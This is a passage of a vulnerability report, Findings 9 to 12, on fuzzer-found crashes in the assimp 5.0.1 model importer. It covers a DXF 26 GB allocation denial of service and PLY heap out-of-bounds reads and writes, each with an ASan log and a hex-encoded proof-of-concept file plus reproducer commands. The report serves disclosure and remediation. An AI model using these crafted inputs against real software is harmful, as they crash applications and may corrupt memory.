## Finding 9: DXF POLYLINE vertex count (group code 71) unbounded -> reserve 26.4 GB allocation abort (OOM DoS)

- **Severity**: medium
- **CWE**: CWE-789
- **Sanitizer**: AddressSanitizer
- **Location**: `code/AssetLib/DXF/DXFLoader.cpp:630 in DXFImporter::ParsePolyLine (std::vector<aiVector3f>::reserve)`

**Root cause.** For a DXF POLYLINE entity, group code 71 (optional vertex count) and 72 (optional face count) are parsed straight from text into a signed integer, then ParsePolyLine directly calls line.positions.reserve(vguess)/line.indices.reserve(iguess) (DXFLoader.cpp:628-635) with no bounds check. The POC sets 71=3333333333333333333, making reserve request 0x6279ffffc ≈ 26.4 GB -> ASan out-of-memory abort.

**Impact.** A 211-byte file makes the process request a 26.4 GB allocation and abort: unauthenticated resource-exhaustion DoS. The DXF textual parser is broadly reachable via content sniffing.

**Remediation.** Bounds-check group codes 71/72 and reconcile the reserve with the amount of data actually present in the file; treat out-of-range values as an error.

**Reproduction.**

- PoC file: `id:000007,sig:06,src:000011,time:70978,execs:100574,op:havoc,rep:2`
- Exit code: `134`

```
Reading 211 bytes from afl_crashes/id:000007,sig:06,src:000011,time:70978,execs:100574,op:havoc,rep:2
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Drawing Interchange Format (DXF) Importer.
=================================================================
==144780==ERROR: AddressSanitizer: out of memory: allocator is trying to allocate 0x6279ffffc bytes
    #4 0x5642b66a3117 in std::vector<aiVector3t<float>, ...>::reserve(unsigned long) /usr/.../bits/vector.tcc:78:22
    #5 0x5642b69af854 in Assimp::DXFImporter::ParsePolyLine(...) /src/assimp/code/AssetLib/DXF/DXFLoader.cpp:630:28
    #6 0x5642b699df76 in Assimp::DXFImporter::ParseEntities(...) /src/assimp/code/AssetLib/DXF/DXFLoader.cpp:532:13
    #7 0x5642b699adb8 in Assimp::DXFImporter::InternReadFile(...) /src/assimp/code/AssetLib/DXF/DXFLoader.cpp:185:13
==144780==HINT: if you don't care about these errors you may set allocator_may_return_null=1
SUMMARY: AddressSanitizer: out-of-memory /src/assimp/code/AssetLib/DXF/DXFLoader.cpp:630:28 in Assimp::DXFImporter::ParsePolyLine(...)
==144780==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v9.dxf').write_bytes(binascii.unhexlify('300a53454354494f4e0a320a454e5449544945530a300a504f4c594c494e450a380a300a36360a310a37300a36340a37310a333333333333333333333333333333333333330a31300a302e300a32300a302e300a33300a302e300a300a5645525445580a380a300a31300a312e300a32300a302e300a33300a302e300a300a5645525445580a380a300a31300a302e300a32300a312e300a33300a302e300a300a5645525445580a380a300a37310a310a37320a320a37330a330a300a534551454e440a300a454e445360430a300a454f460a'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v9.dxf
# expected: AddressSanitizer: out of memory: allocator is trying to allocate 0x6279ffffc bytes @ DXFLoader.cpp:630 ParsePolyLine (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 10: Malformed PLY mesh -> FindDegeneratesProcess face-index OOB read (4B) / SEGV

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `code/PostProcessing/FindDegenerates.cpp:194 in FindDegeneratesProcess::ExecuteOnMesh (aiVector3t<float>::operator==, vector3.inl:214)`

**Root cause.** PLY faces reference vertices beyond the declared count (faces reference 4+ vertices while the mesh has only 3), producing an invalid mesh. During post-processing, FindDegeneratesProcess::ExecuteOnMesh (FindDegenerates.cpp:194) walks the in-face indices and compares mVertices[face.mIndices[t]] coordinates; operator== (vector3.inl:214) reads 4B at an OOB index (ASan: 4 bytes after a 40-byte region); an extreme variant SEGVs directly.

**Impact.** Real OOB read (2 files HBO + 1 file SEGV), deterministic crash under ASan. Usable as a crash / infoleak primitive; same root cause family as V11/V12 (unvalidated face indices).

**Remediation.** Validate face vertex indices at import time, and have FindDegenerates verify each face.mIndices[] before dereferencing mVertices.

**Reproduction.**

- PoC file: `id:000009,sig:06,src:000008,time:2321,execs:2631,op:quick,pos:194`
- Exit code: `134`

```
Reading 206 bytes from afl_crashes/id:000009,sig:06,src:000008,time:2321,execs:2631,op:quick,pos:194
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Stanford Polygon Library (PLY) Importer.
Info,  T0: Entering post processing pipeline
=================================================================
==144810==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7b86f62e053c at pc 0x5587cc34c4a6 ...
READ of size 4 at 0x7b86f62e053c thread T0
    #0 0x5587cc34c4a5 in aiVector3t<float>::operator==(aiVector3t<float> const&) const /src/assimp/include/assimp/vector3.inl:214:12
    #1 0x5587cc34c4a5 in Assimp::FindDegeneratesProcess::ExecuteOnMesh(aiMesh*) /src/assimp/code/PostProcessing/FindDegenerates.cpp:194:58
    #2 0x5587cc3488fe in Assimp::FindDegeneratesProcess::Execute(aiScene*) /src/assimp/code/PostProcessing/FindDegenerates.cpp:101:96
0x7b86f62e053c is located 4 bytes after 40-byte region [0x7b86f62e0510,0x7b86f62e0538)
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/assimp/include/assimp/vector3.inl:214:12 in aiVector3t<float>::operator==(...) const
==144810==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v10.ply').write_bytes(binascii.unhexlify('706c790a666f726d61742062696e6172795f6c69312e300a656c656d656e742076657274657820330a70726f706572747920666c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656c656d656e74206661636520310a70726f7065727479206c69737420756368617220696e74207665727465785f696e64696365730a656e645f6865616465720a0000000000000000000000000000803f0000000000000000000000000000803f0000000003090000000100000002000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v10.ply
# expected: AddressSanitizer: heap-buffer-overflow READ of size 4 @ vector3.inl:214 operator== in FindDegeneratesProcess::ExecuteOnMesh (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 11: Malformed PLY mesh -> GenVertexNormalsProcess OOB write (8B) into normal array

- **Severity**: high
- **CWE**: CWE-787
- **Sanitizer**: AddressSanitizer
- **Location**: `code/PostProcessing/GenVertexNormalsProcess.cpp:151 in GenVertexNormalsProcess::GenMeshVertexNormals (WRITE of size 8)`

**Root cause.** PLY faces with out-of-range vertex indices reach GenVertexNormalsProcess::GenMeshVertexNormals; line 151 `pMesh->mNormals[face.mIndices[i]] = vNor;` writes the normal array at an out-of-range index. ASan: WRITE of size 8 at 96 bytes after a 36-byte region (mNormals was allocated for only 3 vertices but the index targets ~vertex 11). This is a clear heap out-of-bounds write.

**Impact.** A clear heap OOB write that can corrupt heap objects/metadata following the normal array; with heap grooming in an unhardened release build it is a write primitive that could be advanced toward code execution (under ASan it is a deterministic crash / DoS).

**Remediation.** (1) Validate in the PLY importer that face indices < mNumVertices; (2) in GenMeshVertexNormals check index validity and that the normal buffer covers the referenced vertex before writing mNormals[...].

**Reproduction.**

- PoC file: `id:000049,sig:06,src:000008,time:78289,execs:19910,op:havoc,rep:1`
- Exit code: `134`

```
Reading 206 bytes from afl_crashes/id:000049,sig:06,src:000008,time:78289,execs:19910,op:havoc,rep:1
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Stanford Polygon Library (PLY) Importer.
Info,  T0: Entering post processing pipeline
Info,  T0: Points: 0, Lines: 0, Triangles: 1, Polygons: 0 (Meshes, X = removed)
Info,  T0: FindInvalidDataProcess finished. Found issues ...
=================================================================
==145314==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7b516a5e06d4 at pc 0x560ba5c04ef5 ...
WRITE of size 8 at 0x7b516a5e06d4 thread T0
    #0 0x560ba5c04ef4 in Assimp::GenVertexNormalsProcess::GenMeshVertexNormals(aiMesh*, unsigned int) /src/assimp/code/PostProcessing/GenVertexNormalsProcess.cpp:151:47
    #1 0x560ba5c008a6 in Assimp::GenVertexNormalsProcess::Execute(aiScene*) /src/assimp/code/PostProcessing/GenVertexNormalsProcess.cpp:96:13
0x7b516a5e06d4 is located 96 bytes after 36-byte region [0x7b516a5e0650,0x7b516a5e0674)
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/assimp/code/PostProcessing/GenVertexNormalsProcess.cpp:151:47 in Assimp::GenVertexNormalsProcess::GenMeshVertexNormals(aiMesh*, unsigned int)
==145314==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v11.ply').write_bytes(binascii.unhexlify('706c790a666f726d61742062696e6172795f6c69312e300a656c656d656e742076657274657820330a70726f706572747920666c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656c656d656e74206661636520310a70726f7065727479206c69737420756368617220696e74207665727465785f696e64696365730a656e645f6865616465720a0000000000000000000000000000803f0000000000000000000000000000803f0000000003000000000b00000002000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v11.ply
# expected: AddressSanitizer: heap-buffer-overflow WRITE of size 8 (96 bytes after 36-byte region) @ GenVertexNormalsProcess.cpp:151 (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 12: Malformed PLY mesh -> FindInvalidDataProcess OOB vector<bool> mask write -> SEGV

- **Severity**: high
- **CWE**: CWE-787
- **Sanitizer**: AddressSanitizer
- **Location**: `code/PostProcessing/FindInvalidDataProcess.cpp:329 in FindInvalidDataProcess::ProcessMesh (std::vector<bool> assignment)`

**Root cause.** FindInvalidDataProcess::ProcessMesh builds dirtyMask of size mNumVertices and then executes dirtyMask[f.mIndices[i]] = false for every face index (FindInvalidDataProcess.cpp:329). When a PLY face index is out of range, the assignment writes past dirtyMask -> SEGV (ASan: WRITE on an unknown address; crash frame is std::_Bit_reference::operator=).

**Impact.** A real OOB write that SEGVs: deterministic DoS under ASan; in release builds it corrupts heap memory behind the vector<bool> mask (a bit-level OOB write primitive), a potential memory-corruption vector.

**Remediation.** (1) Validate face indices at import time; (2) in ProcessMesh check f.mIndices[i] < dirtyMask.size() before writing (or use a checked bitset).

**Reproduction.**

- PoC file: `id:000046,sig:06,src:000008,time:73744,execs:19421,op:havoc,rep:1`
- Exit code: `134`

```
Reading 201 bytes from afl_crashes/id:000046,sig:06,src:000008,time:73744,execs:19421,op:havoc,rep:1
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Stanford Polygon Library (PLY) Importer.
Info,  T0: Entering post processing pipeline
Info,  T0: Points: 1, Lines: 0, Triangles: 0, Polygons: 0 (Meshes, X = removed)
AddressSanitizer:DEADLYSIGNAL
=================================================================
==145284==ERROR: AddressSanitizer: SEGV on unknown address 0x7bea5bee04b0 (pc 0x55c84280ecce ...)
==145284==The signal is caused by a WRITE memory access.
    #0 0x55c84280ecce in std::_Bit_reference::operator=(bool) /usr/lib/gcc/.../stl_bvector.h:95:8
    #1 0x55c84280ecce in Assimp::FindInvalidDataProcess::ProcessMesh(aiMesh*) /src/assimp/code/PostProcessing/FindInvalidDataProcess.cpp:329:38
    #2 0x55c84280d084 in Assimp::FindInvalidDataProcess::Execute(aiScene*) /src/assimp/code/PostProcessing/FindInvalidDataProcess.cpp:120:22
AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /src/assimp/code/PostProcessing/FindInvalidDataProcess.cpp:329:38 in Assimp::FindInvalidDataProcess::ProcessMesh(aiMesh*)
==145284==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v12.ply').write_bytes(binascii.unhexlify('706c790a666f726d61742062696e6172795f6c69312e300a656c656d656e742076657274657820330a70726f706572747920666c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656c656d656e74206661636520310a70726f7065727479206c69737420756368617220696e74207665727465785f696e64696365730a656e645f6865616465720a0000000000000000000000000000803f000000000000000000803f0000000003000000000100000002000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v12.ply
# expected: AddressSanitizer: SEGV (WRITE, std::_Bit_reference::operator=) @ FindInvalidDataProcess.cpp:329 ProcessMesh (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---
